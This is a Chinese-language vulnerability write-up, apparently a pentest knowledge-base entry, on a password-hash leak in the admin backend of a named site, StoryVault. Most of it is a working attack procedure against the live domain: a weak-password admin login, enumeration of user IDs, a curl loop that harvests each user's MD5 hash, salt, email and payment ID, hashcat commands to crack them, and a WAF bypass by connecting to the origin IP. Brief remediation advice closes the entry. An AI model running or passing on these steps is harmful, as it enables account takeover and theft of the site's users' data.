# StoryVault 后台用户详情 —— 明文口令哈希+salt 泄露（可枚举）

## 基本信息
- 产品：StoryVault（PHP 自研后台，后台路径前缀 `/backs`，前台域名 www.storyvault.vip）
- 入口：`GET /backs/user/detail?id=<用户id>&_json=1`
- 鉴权：任意后台会话（实测为超管），无字段级脱敏
- 危害：每个用户返回 `password`(32位MD5) + `salt`(16位hex) + `email` + `dogpay_open_id` + 资产余额 → 离线爆破后接管前台用户账号

## 复现步骤

### 1. 取得后台会话
同产品弱口令入口（另见知识库条目 `storyvault-backs-login-weak-password-admin-123456-superadmin`）：
```http
POST /backs/login/doLogin HTTP/1.1
Host: www.storyvault.vip
Content-Type: application/x-www-form-urlencoded

username=admin&password=<REDACTED>
```
成功响应：
```http
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=<SESSION_ID>

{"code":200,"msg":"登录成功"}
```

### 2. 枚举用户总数 / id 范围
```http
GET /backs/user/index?_json=1&pageSize=100 HTTP/1.1
Host: www.storyvault.vip
Cookie: PHPSESSID=<SESSION_ID>
```
判据：返回 `total`（实测 total=9），据此确定 id 上界。

### 3. 按 id 取详情
```http
GET /backs/user/detail?id=9&_json=1 HTTP/1.1
Host: www.storyvault.vip
Cookie: PHPSESSID=<SESSION_ID>
```
响应（字段值已脱敏，字段名与结构保持原样）：
```json
HTTP/1.1 200 OK
{
  "code": 200,
  "data": {
    "user": {
      "id": 9,
      "uid": "10008",
      "username": "<USERNAME>",
      "email": "<REDACTED_EMAIL>",
      "dogpay_open_id": "<PAY_OPEN_ID>",
      "password": "<REDACTED_MD5>",
      "salt": "<REDACTED_SALT>"
    },
    "asset": {
      "withdraw_balance": "<余额>"
    }
  }
}
```

批量采集：
```bash
for i in $(seq 1 9); do
  curl -sk --noproxy '*' -b ck.txt \
    "https://www.storyvault.vip/backs/user/detail?id=$i&_json=1"; echo
done
```

### 4. 离线破解
```bash
# 目标是 md5+salt 组合，按实际拼接顺序二选一
hashcat -m 20 '<hash>:<salt>' wordlist.txt     # md5($pass.$salt)
hashcat -m 10 '<hash>:<salt>' wordlist.txt     # md5($salt.$pass)
# 或统一走 -m 0 分别算 md5(pass.salt) / md5(salt.pass) 比对
```

## 判据
- `code=200` 且 `data.user.password` 为 32 位十六进制、`data.user.salt` 非空 → 泄露成立。
- 换任意 `id` 仍返回他人完整资料 → 存在越权/无归属校验的批量枚举（水平遍历）。

## 常见失败原因
- 未带 `Cookie: PHPSESSID=...` → 返回登录页或 `code!=200`。
- 未加 `_json=1` → 返回 HTML 渲染页面而非 JSON，解析失败。
- 直连被 CDN/WAF 拦截 → 必须 `curl --resolve www.storyvault.vip:443:<ORIGIN_IP>` + `--noproxy '*'` 打源站。
- `id` 不存在时通常返回空 `data` 而非报错，遍历时不要以"有返回"当作命中。

## 处置建议
- 后台列表/详情接口应移除 `password`/`salt` 字段，或改为前端不可见的单向校验调用。
- 详情接口加归属校验（仅能查自己）或操作审计；后台会话加二次认证与 IP 绑定。
- 用户口令应改为 bcrypt/argon2 存储，MD5+salt 已可被 GPU 高速爆破。
